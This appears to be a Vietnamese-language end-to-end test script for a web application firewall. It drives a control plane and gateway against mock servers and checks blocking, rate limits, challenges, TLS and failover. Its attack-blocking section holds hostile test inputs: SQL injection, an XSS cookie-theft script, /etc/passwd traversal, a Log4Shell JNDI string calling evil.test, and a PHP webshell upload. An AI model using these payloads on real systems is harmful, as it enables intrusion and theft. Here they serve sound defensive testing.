#!/usr/bin/env python3
"""Kiểm thử đầu cuối: control plane + gateway + máy chủ gốc thật, chỉ dùng thư viện chuẩn và curl.

    DATABASE_URL=postgres://waf:waf@localhost/waf_e2e tests/e2e.py target/release

Cơ sở dữ liệu phải trống. Thêm --keep để giữ các tiến trình chạy sau khi kiểm thử xong.
"""
import base64, hashlib, http.server, ipaddress, json, os, re, signal, socket, socketserver, struct, subprocess, sys, tempfile, threading, time, urllib.error, urllib.parse, urllib.request

BIN, KEEP = sys.argv[1], "--keep" in sys.argv
TMP = tempfile.mkdtemp(prefix="hwaf-e2e-")
API, HTTP, HTTPS = 18080, 18081, 18443
procs, fails, seen = [], [], []


class Origin(http.server.BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def do_GET(self):
        n = int(self.headers.get("content-length") or 0)
        body = b""
        if self.headers.get("transfer-encoding") == "chunked":
            while size := int(self.rfile.readline().strip() or b"0", 16):
                body += self.rfile.read(size); self.rfile.readline()
            self.rfile.readline()
        else:
            body = self.rfile.read(n)
        out = json.dumps({"origin": self.server.server_port, "path": self.path, "len": len(body), "sha": hashlib.sha256(body).hexdigest(), "headers": {k.lower(): v for k, v in self.headers.items()}}).encode()
        seen.append(self.path)
        self.send_response(200)
        self.send_header("content-type", "application/json"); self.send_header("server", "Secret/1.0"); self.send_header("x-powered-by", "PHP/5")
        self.send_header("content-length", str(len(out))); self.end_headers()
        self.wfile.write(out)

    do_POST = do_PUT = do_DELETE = do_HEAD = do_GET
    log_message = lambda *a: None


class Server(http.server.ThreadingHTTPServer):
    request_queue_size, daemon_threads = 128, True


def origin(port):
    s = Server(("127.0.0.1", port), Origin)
    threading.Thread(target=s.serve_forever, daemon=True).start()
    return s


class Dns(socketserver.BaseRequestHandler):
    """Chỉ biết một bot thật: 66.249.66.1 <-> crawl-66-249-66-1.googlebot.com."""
    def handle(self):
        q, sock = self.request
        labels, i = [], 12
        while q[i]:
            labels.append(q[i + 1:i + 1 + q[i]].decode().lower()); i += q[i] + 1
        name, qtype, end = ".".join(labels), struct.unpack(">H", q[i + 1:i + 3])[0], i + 5
        bot = "crawl-66-249-66-1.googlebot.com"
        data = None
        if qtype == 12 and name == "1.66.249.66.in-addr.arpa":
            data = b"".join(bytes([len(l)]) + l.encode() for l in bot.split(".")) + b"\0"
        elif qtype == 1 and name == bot: data = ipaddress.ip_address("66.249.66.1").packed
        known = data or name == bot
        head = q[:2] + (b"\x81\x80" if known else b"\x81\x83") + struct.pack(">HHHH", 1, bool(data), 0, 0)
        ans = b"\xc0\x0c" + struct.pack(">HHIH", qtype, 1, 60, len(data)) + data if data else b""
        sock.sendto(head + q[12:end] + ans, self.client_address)


class Smtp(socketserver.StreamRequestHandler):
    def handle(self):
        say = lambda t: self.wfile.write(t + b"\r\n")
        say(b"220 e2e"); data = False; buf = b""
        for line in self.rfile:
            if data:
                if line == b".\r\n": data = False; mails.append(buf); say(b"250 ok")
                else: buf += line
            elif line[:4].upper() == b"DATA": data, buf = True, b""; say(b"354 go")
            elif line[:4].upper() == b"QUIT": say(b"221 bye"); return
            else: say(b"250 ok")


class Sink(http.server.BaseHTTPRequestHandler):
    """Vừa là nguồn IP xấu, vừa là nơi nhận webhook."""
    def do_GET(self):
        self.send_response(200); self.end_headers(); self.wfile.write(b"; nguon thu\n45.9.0.0/16 ; S1\n0.0.0.0/0\n127.0.0.0/8\n")

    def do_POST(self):
        hooks.append((self.path, dict(self.headers), json.loads(self.rfile.read(int(self.headers["content-length"])))))
        self.send_response(200); self.end_headers()
    log_message = lambda *a: None


mails, hooks = [], []


def serve(s):
    threading.Thread(target=s.serve_forever, daemon=True).start()


def start(name, env):
    log = open(f"{TMP}/{name}.log", "a")
    p = subprocess.Popen([f"{BIN}/{name}"], env={**os.environ, **env}, stdout=log, stderr=log)
    procs.append(p)
    return p


def api(method, path, body=None, status=False):
    r = urllib.request.Request(f"http://127.0.0.1:{API}/api/v1{path}", None if body is None else json.dumps(body).encode(), {"content-type": "application/json", "x-requested-with": "e2e", "cookie": api.cookie}, method=method)
    try:
        with api.opener.open(r, timeout=20) as x:
            api.cookie = (x.headers.get("set-cookie") or api.cookie).split(";")[0]
            t = x.read()
            return x.status if status else (json.loads(t) if t else None)
    except urllib.error.HTTPError as e:
        if status: return e.code
        raise SystemExit(f"{method} {path}: {e.code} {e.read().decode()}")
api.cookie, api.opener = "", urllib.request.build_opener(urllib.request.ProxyHandler({}))


def curl(host, path, ip="198.51.100.1", *args, tls=False, data=None):
    port, scheme = (HTTPS, "https") if tls else (HTTP, "http")
    c = ["curl", "-sk", "--noproxy", "*", "--path-as-is", "--resolve", f"{host}:{port}:127.0.0.1", "-H", f"Host: {host}", "-H", f"X-Test-IP: {ip}", "-A", "Mozilla/5.0 e2e", "-D", f"{TMP}/h", "-o", f"{TMP}/b", "-w", "%{http_code} %{http_version}", *args]
    if data is not None: c += ["--data-binary", "@-"]
    r = subprocess.run(c + [f"{scheme}://{host}:{port}{path}"], input=data, capture_output=True, timeout=30)
    code, ver = r.stdout.decode().split()
    body = open(f"{TMP}/b", "rb").read() if int(code) else b""
    return int(code), body, open(f"{TMP}/h").read().lower() if int(code) else "", ver


def check(name, ok, info=""):
    print(("  ok   " if ok else "  LỖI  ") + name + ("" if ok else f"  -> {info}"), flush=True)
    if not ok: fails.append(name)


def until(f, secs=20):
    end = time.time() + secs
    while time.time() < end:
        try:
            if v := f(): return v
        except Exception: pass
        time.sleep(0.2)
    return None


def synced():
    """Chờ gateway nhận cấu hình mới nhất."""
    return until(lambda: (n := api("GET", "/nodes")[0])["config_version"] == n["latest_version"], 30)


def main():
    signal.signal(signal.SIGTERM, lambda *_: sys.exit(1))
    for port in (API, HTTP, HTTPS):
        with socket.socket() as s:
            if s.connect_ex(("127.0.0.1", port)) == 0: raise SystemExit(f"Cổng {port} đang bận")
    a, b = origin(19001), origin(19002)
    aenv = {"WAF_API_LISTEN": f"127.0.0.1:{API}", "WAF_SECRET_KEY": "e2e-secret-e2e-secret-e2e-secret-00", "WAF_ADMIN_EMAIL": "admin@example.vn", "WAF_PUBLIC_URL": f"http://127.0.0.1:{API}", "WAF_EDGE_TARGETS": "edge.example.vn", "WAF_ALLOW_PRIVATE_WEBHOOKS": "true", "WAF_SMTP_URL": "smtp://127.0.0.1:19025", "WAF_SMTP_FROM": "HiTechCloud WAF <waf@example.vn>"}
    serve(socketserver.ThreadingUDPServer(("127.0.0.1", 19053), Dns)); serve(socketserver.ThreadingTCPServer(("127.0.0.1", 19025), Smtp)); serve(Server(("127.0.0.1", 19080), Sink))
    aenv.update({k: v for k, v in os.environ.items() if k.startswith("WAF_ACME")})
    cp = start("waf-api", aenv)
    link = until(lambda: re.search(r"/activate#(\S+)", re.sub(r"\x1b\[[0-9;]*m", "", open(f"{TMP}/waf-api.log").read())))
    if not link: sys.exit(open(f"{TMP}/waf-api.log").read())
    until(lambda: api.opener.open(f"http://127.0.0.1:{API}/healthz").status == 200)
    pw = "mat-khau-E2E-manh-1"
    api("POST", "/auth/activate", {"token": link[1], "password": pw})
    api("POST", "/auth/login", {"email": "admin@example.vn", "password": pw})
    me = api("GET", "/auth/me")
    api("PATCH", f"/organizations/{me['org_id']}", {"allow_private_upstream": True})
    token = api("POST", "/nodes", {"name": "e2e-1", "region": "local"})["token"]
    genv = {"WAF_CONTROL_URL": f"http://127.0.0.1:{API}", "WAF_NODE_TOKEN": token, "WAF_HTTP_LISTEN": f"127.0.0.1:{HTTP}", "WAF_HTTPS_LISTEN": f"127.0.0.1:{HTTPS}", "WAF_CACHE_FILE": f"{TMP}/snapshot.bin", "WAF_THREADS": "2", "WAF_DNS_SERVER": "127.0.0.1:19053"}
    gw = start("waf-gateway", genv)

    def site(domain, policy=None, ups=None):
        p = {"real_ip": {"header": "X-Test-IP", "trusted_proxies": ["127.0.0.0/8"]}, **(policy or {})}
        s = api("POST", "/sites", {"name": domain, "domains": [domain], "upstreams": ups or [{"host": "127.0.0.1", "port": 19001}, {"host": "127.0.0.1", "port": 19002}], "policy": p})
        api("POST", f"/sites/{s['id']}/domains/{s['domains'][0]['id']}/verify", {"force": True})
        return s["id"]

    shop = site("shop.test")
    site("mon.test", {"mode": "monitor"})
    site("attack.test", {"under_attack": True})
    site("dead.test", ups=[{"host": "127.0.0.1", "port": 19009}])
    api("POST", "/sites", {"name": "chưa xác minh", "domains": ["pending.test"], "upstreams": [{"host": "127.0.0.1", "port": 19001}]})
    api("POST", "/rules", {"site_id": shop, "name": "khoá quản trị", "action": "block", "conditions": [{"field": "path", "op": "starts_with", "values": ["/admin"]}, {"field": "ip", "op": "not_in", "values": ["203.0.113.0/24"]}]})
    api("POST", "/rules", {"site_id": shop, "name": "ngoại lệ", "action": "allow", "priority": 1, "conditions": [{"field": "path", "op": "equals", "values": ["/webhook"]}]})
    api("POST", "/ip-entries", {"site_id": shop, "kind": "deny", "nets": ["192.0.2.0/24"]})
    api("POST", "/ip-entries", {"site_id": shop, "kind": "allow", "nets": ["203.0.113.50"]})
    api("POST", f"/sites/{shop}/rate-limits", {"name": "đăng nhập", "path_prefix": "/login", "methods": ["POST"], "requests": 3, "window_secs": 60, "action": "block"})
    check("gateway đồng bộ cấu hình", bool(synced()), open(f"{TMP}/waf-gateway.log").read()[-800:])

    print("Chuyển tiếp")
    c, body, h, _ = curl("shop.test", "/san-pham?q=áo+khoác&page=2".replace("á", "%C3%A1"), "198.51.100.1")
    j = json.loads(body) if c == 200 else {}
    check("request hợp lệ tới máy chủ gốc", c == 200 and j["path"].startswith("/san-pham"), (c, body[:200]))
    check("máy chủ gốc nhận IP thật và host gốc", j.get("headers", {}).get("x-real-ip") == "198.51.100.1" and j["headers"]["host"] == "shop.test", j.get("headers"))
    check("ẩn thông tin máy chủ, thêm tiêu đề bảo mật", "secret/1.0" not in h and "php/5" not in h and "x-content-type-options" in h, h)
    blob = os.urandom(3_000_000)
    c, body, *_ = curl("shop.test", "/upload", "198.51.100.1", "-H", "content-type: application/octet-stream", data=blob)
    check("nội dung 3 MB đến nguyên vẹn", c == 200 and json.loads(body)["sha"] == hashlib.sha256(blob).hexdigest(), (c, body[:100]))
    c, body, *_ = curl("shop.test", "/upload", "198.51.100.1", "-H", "content-type: application/json", "-H", "transfer-encoding: chunked", data=b'{"ten":"Nguyen Van A"}')
    check("nội dung chunked đến nguyên vẹn", c == 200 and json.loads(body)["len"] == 22, (c, body[:100]))
    check("quá 10 MB trả 413", curl("shop.test", "/upload", "198.51.100.1", data=b"a" * 11_000_000)[0] == 413)
    check("tên miền lạ trả 404", curl("nobody.test", "/")[0] == 404)
    check("tên miền chưa xác minh trả 404", curl("pending.test", "/")[0] == 404)
    check("máy chủ gốc chết trả 502", curl("dead.test", "/")[0] == 502)

    print("Chặn tấn công")
    n = len(seen)
    attacks = {
        "SQLi trên URL": ("/p?id=1%27%20UNION%20SELECT%20username,password%20FROM%20users--", []),
        "XSS": ("/s?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E", []),
        "duyệt thư mục": ("/static/../../../../etc/passwd", []),
        "duyệt thư mục mã hoá kép": ("/d?f=%252e%252e%252f%252e%252e%252fetc%252fpasswd", []),
        "Log4Shell trong header": ("/", ["-H", "X-Api-Version: ${jndi:ldap://evil.test/a}"]),
        "tệp nhạy cảm": ("/.git/config", []),
    }
    for i, (name, (path, args)) in enumerate(attacks.items()):
        c, body, *_ = curl("shop.test", path, f"198.51.100.{20+i}", *args)
        check(name, c == 403 and "Mã sự kiện".encode() in body, c)
    ip = iter(range(40, 60)); nx = lambda: f"198.51.100.{next(ip)}"
    check("SQLi trong JSON", curl("shop.test", "/api", nx(), "-H", "content-type: application/json", data=b'{"u":{"n":"admin\' OR 1=1-- "}}')[0] == 403)
    mp = b"--X\r\nContent-Disposition: form-data; name=\"f\"; filename=\"a.php\"\r\nContent-Type: image/png\r\n\r\n<?php system($_GET['c']); ?>\r\n--X--\r\n"
    check("webshell trong multipart", curl("shop.test", "/up", nx(), "-H", "content-type: multipart/form-data; boundary=X", data=mp)[0] == 403)
    pad = json.dumps({"pad": "x" * 200_000, "q": "1 UNION SELECT password FROM users"}).encode()
    check("tấn công sau 200 KB dữ liệu đệm", curl("shop.test", "/api", nx(), "-H", "content-type: application/json", data=pad)[0] == 403)
    check("không request tấn công nào tới máy chủ gốc", len(seen) == n, seen[n:])
    t = time.time(); curl("shop.test", "/api", nx(), data=os.urandom(3_000_000)); t = time.time() - t
    check("nội dung nhị phân 3 MB không làm nghẽn engine", t < 2, t)

    print("Chính sách")
    c, body, *_ = curl("mon.test", "/p?id=1%27%20UNION%20SELECT%20a%20FROM%20users--", nx())
    check("chế độ giám sát vẫn cho qua", c == 200, c)
    check("quy tắc chặn theo đường dẫn và IP", curl("shop.test", "/admin/x", nx())[0] == 403)
    check("lách bằng //admin và %61dmin bị chặn", [curl("shop.test", p, nx())[0] for p in ("//admin", "/%61dmin", "/x/../admin")] == [403] * 3)
    check("IP được loại trừ vào được /admin", curl("shop.test", "/admin/x", "203.0.113.9")[0] == 200)
    check("quy tắc cho phép bỏ qua engine", curl("shop.test", "/webhook", nx(), data=b"q=1' UNION SELECT a FROM users--")[0] == 200)
    check("danh sách chặn IP", curl("shop.test", "/", "192.0.2.7")[0] == 403)
    check("danh sách cho phép IP", curl("shop.test", "/?q=%3Cscript%3Ealert(1)%3C/script%3E", "203.0.113.50")[0] == 200)
    codes = [curl("shop.test", "/login", "198.51.100.90", data=b"u=a")[0] for _ in range(5)]
    check("giới hạn tần suất: 3 lần qua, sau đó 429", codes == [200, 200, 200, 429, 429], codes)
    check("IP khác không bị ảnh hưởng", curl("shop.test", "/login", "198.51.100.91", data=b"u=a")[0] == 200)
    for _ in range(10): curl("shop.test", "/?q=%3Cscript%3Ealert(1)%3C/script%3E", "198.51.100.99")
    check("tự động cấm IP sau 10 lần bị chặn", curl("shop.test", "/", "198.51.100.99")[0] == 403)

    print("Thử thách trình duyệt")
    c, body, *_ = curl("attack.test", "/trang?a=1", "198.51.100.5")
    m = re.search(r'data-p="([^"]+)" data-r="([^"]+)"', body.decode())
    check("chế độ khẩn cấp trả trang kiểm tra", c in (403, 503) and bool(m), c)
    if m:
        p = m[1]; k = next(i for i in range(5_000_000) if hashlib.sha256(f"{p}:{i}".encode()).digest()[:2] == b"\0\0")
        q = urllib.parse.urlencode({"p": p, "n": k, "r": "/trang?a=1"})
        c, _, h, _ = curl("attack.test", "/.hwaf/verify?" + q, "198.51.100.5")
        ck = re.search(r"(?i)set-cookie: (hwaf_clearance=[^;\r]+)", open(f"{TMP}/h").read())
        check("giải đúng được cấp cookie", c in (302, 303, 307) and bool(ck), (c, h))
        if ck:
            check("có cookie thì vào được", curl("attack.test", "/", "198.51.100.5", "-b", ck[1])[0] == 200)
            check("cookie không dùng được từ IP khác", curl("attack.test", "/", "198.51.100.6", "-b", ck[1])[0] != 200)

    print("Bot, nguồn IP xấu, ngoại lệ, bảo trì")
    ri = {"real_ip": {"header": "X-Test-IP", "trusted_proxies": ["127.0.0.0/8"]}}
    feed = api("POST", "/threat-feeds", {"name": "thử", "url": "http://127.0.0.1:19080/drop.txt"})
    feed = api("POST", f"/threat-feeds/{feed['id']}/refresh")
    check("tải nguồn IP xấu, bỏ dải nguy hiểm", feed["entries"] == 1 and not feed["last_error"], feed)
    adv = {**ri, "under_attack": True, "threat_intel": True, "bots": {"ai_crawlers": "block", "verify_search_bots": True}, "block_page": {"title": "Cửa hàng tạm dừng", "contact": "<b>hotro</b>"}}
    new = site("new.test", adv); synced()
    ua = lambda host, ip, agent, path="/": curl(host, path, ip, "-A", agent)
    G = "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"
    c, body, *_ = ua("new.test", "45.9.1.2", "Mozilla/5.0")
    check("chặn IP trong nguồn xấu, trang chặn riêng đã thoát HTML", c == 403 and "Cửa hàng tạm dừng".encode() in body and b"<b>" not in body, (c, body[-300:]))
    c, body, *_ = ua("new.test", "198.51.100.150", "Mozilla/5.0; GPTBot/1.2")
    check("chặn bot AI", c == 403 and "Mã sự kiện".encode() in body, c)
    check("Googlebot thật qua được chế độ khẩn cấp", ua("new.test", "66.249.66.1", G)[0] == 200)
    check("Googlebot thật vẫn bị kiểm tra tấn công", ua("new.test", "66.249.66.1", G, "/.git/config")[0] == 403)
    c, body, *_ = ua("new.test", "198.51.100.151", G)
    check("Googlebot giả bị chặn", c == 403 and b"data-p=" not in body, c)
    bad = "/bai-viet/sua?nd=%3Cscript%3Ealert(1)%3C/script%3E"
    c, body, *_ = curl("shop.test", bad, "198.51.100.152")
    eid = re.search(r"<code>([0-9a-f-]{36})</code>", body.decode())[1]
    ev = until(lambda: api("GET", f"/events/{eid}", status=True) == 200)
    api("POST", f"/events/{eid}/exception", {"note": "e2e"}); synced()
    check("ngoại lệ từ sự kiện cho qua đúng chỗ", ev and curl("shop.test", bad, "198.51.100.153")[0] == 200)
    check("ngoại lệ không lan sang đường dẫn khác", [curl("shop.test", bad.replace("/bai-viet/sua", p), "198.51.100.154")[0] for p in ("/khac", "/bai-viet/sua/../../khac")] == [403] * 2)
    r = api("POST", f"/sites/{new}/templates/wordpress"); r2 = api("POST", f"/sites/{new}/templates/wordpress")
    check("bộ quy tắc có sẵn không tạo trùng", r["rules"] == 3 and r2 == {"rules": 0, "rate_limits": 0, "skipped": 4}, (r, r2))
    api("POST", "/ip-entries", {"site_id": new, "kind": "allow", "nets": ["203.0.113.60"]})
    api("PATCH", f"/sites/{new}", {"policy": {**ri, "maintenance": {"enabled": True, "message": "Quay lại lúc 9 giờ"}}}); synced()
    c, body, *_ = curl("new.test", "/", "198.51.100.155")
    check("trang bảo trì", c == 503 and "Quay lại lúc 9 giờ".encode() in body, c)
    check("IP cho phép vào được khi bảo trì", curl("new.test", "/", "203.0.113.60")[0] == 200)

    print("Kênh cảnh báo và báo cáo")
    for kind, extra in {"json": {}, "slack": {}, "telegram": {"url": "http://127.0.0.1:19080/bot1:x/sendMessage", "target": "-100"}, "email": {"target": "admin@example.vn"}}.items():
        h = api("POST", "/webhooks", {"name": kind, "kind": kind, "url": f"http://127.0.0.1:19080/{kind}", "topics": ["attack_spike"], **extra})
        t = api("POST", f"/webhooks/{h['id']}/test")
        check(f"gửi thử qua {kind}", t["ok"], t)
        api("DELETE", f"/webhooks/{h['id']}")
    got = {p: (h, b) for p, h, b in hooks}
    check("webhook JSON có chữ ký, Telegram có chat_id", "X-HWAF-Signature" in {k.replace("Hwaf", "HWAF").title().replace("X-Hwaf", "X-HWAF") for k in got["/json"][0]} and got["/bot1:x/sendMessage"][1]["chat_id"] == "-100", got)
    check("thư cảnh báo tới nơi", len(mails) == 1 and b"To: admin@example.vn" in mails[0], mails)
    csv = api.opener.open(urllib.request.Request(f"http://127.0.0.1:{API}/api/v1/events/export?category=xss", headers={"Cookie": api.cookie})).read().decode("utf-8-sig")
    check("xuất sự kiện CSV", csv.startswith('"id"') and "/bai-viet/sua" in csv, csv[:300])
    use = until(lambda: (u := api("GET", "/reports/usage")["data"]) and u[0]["requests"] > 40 and u)
    check("báo cáo mức sử dụng", bool(use), use)

    print("HTTPS")
    subprocess.run(["openssl", "req", "-x509", "-newkey", "ec", "-pkeyopt", "ec_paramgen_curve:P-256", "-nodes", "-keyout", f"{TMP}/k.pem", "-out", f"{TMP}/c.pem", "-days", "60", "-subj", "/O=E2E/CN=shop.test", "-addext", "subjectAltName=DNS:shop.test"], check=True, capture_output=True)
    api("POST", "/certificates", {"cert_pem": open(f"{TMP}/c.pem").read(), "key_pem": open(f"{TMP}/k.pem").read()})
    api("PATCH", f"/sites/{shop}", {"policy": {"force_https": True, "hsts": True, "real_ip": {"header": "X-Test-IP", "trusted_proxies": ["127.0.0.0/8"]}}})
    synced()
    c, body, h, ver = curl("shop.test", "/", tls=True)
    check("HTTP/2 qua TLS, chọn chứng chỉ theo SNI", c == 200 and ver == "2" and json.loads(body)["headers"]["x-forwarded-proto"] == "https", (c, ver))
    check("HSTS", "strict-transport-security" in h, h)
    check("HTTP/2 vẫn chặn tấn công", curl("shop.test", "/?q=%3Cscript%3Ealert(1)%3C/script%3E", "198.51.100.101", tls=True)[0] == 403)
    check("HTTP/2 với nội dung 3 MB", json.loads(curl("shop.test", "/u", "198.51.100.1", "-H", "content-type: application/octet-stream", tls=True, data=blob)[1] or b"{}").get("sha") == hashlib.sha256(blob).hexdigest())
    c, _, h, _ = curl("shop.test", "/a?b=1")
    check("chuyển hướng sang HTTPS", c == 308 and "location: https://shop.test/a?b=1" in h, (c, h))
    check("SNI lạ bị từ chối bắt tay", curl("mon.test", "/", tls=True)[0] == 0)

    print("Số liệu và chịu lỗi")
    ev = until(lambda: (e := api("GET", "/events?category=sqli&limit=100")["data"]) and len(e) >= 4 and e, 20)
    check("sự kiện về control plane", bool(ev), ev)
    acts = {e["action"] for e in api("GET", "/events?limit=200")["data"]}
    check("đủ các loại xử lý", {"blocked", "logged", "challenged", "rate_limited", "banned"} <= acts, acts)
    st = until(lambda: (o := api("GET", "/stats/overview?range=1h"))["totals"]["requests"] > 40 and o, 30)
    check("thống kê tổng quan", bool(st) and st["totals"]["blocked"] > 10 and st["previous"]["requests"] == 0, st and st["totals"])
    a.shutdown(); a.server_close()
    codes = [curl("mon.test", "/", "198.51.100.1")[0] for _ in range(6)]
    check("một máy chủ gốc chết, tự chuyển sang máy còn lại", codes == [200] * 6, codes)
    cp.send_signal(signal.SIGTERM); check("control plane tắt êm", cp.wait(40) == 0)
    check("gateway vẫn chạy khi control plane tắt", curl("mon.test", "/")[0] == 200)
    gw.send_signal(signal.SIGTERM); gw.wait(60)
    raw = open(f"{TMP}/snapshot.bin", "rb").read()
    check("bộ nhớ đệm trên đĩa đã mã hoá", b"shop.test" not in raw and b"PRIVATE" not in raw and b"shop.test" not in base64.b64decode(raw + b"==", validate=False))
    start("waf-gateway", genv)
    check("gateway khởi động lại từ bộ nhớ đệm", bool(until(lambda: curl("mon.test", "/")[0] == 200)))
    check("cấu hình từ bộ nhớ đệm vẫn chặn", curl("shop.test", "/.env", "198.51.100.120", tls=True)[0] == 403)
    if KEEP:
        origin(19001); start("waf-api", aenv)
        print(f"Giao diện: http://127.0.0.1:{API}  tài khoản admin@example.vn / {pw}  (Ctrl+C để dừng)", flush=True)
        signal.pause()


try:
    main()
finally:
    for p in procs:
        if p.poll() is None: p.kill()
    print(f"\n{len(fails)} lỗi" + (f": {fails}. Nhật ký: {TMP}" if fails else ""))
sys.exit(bool(fails))
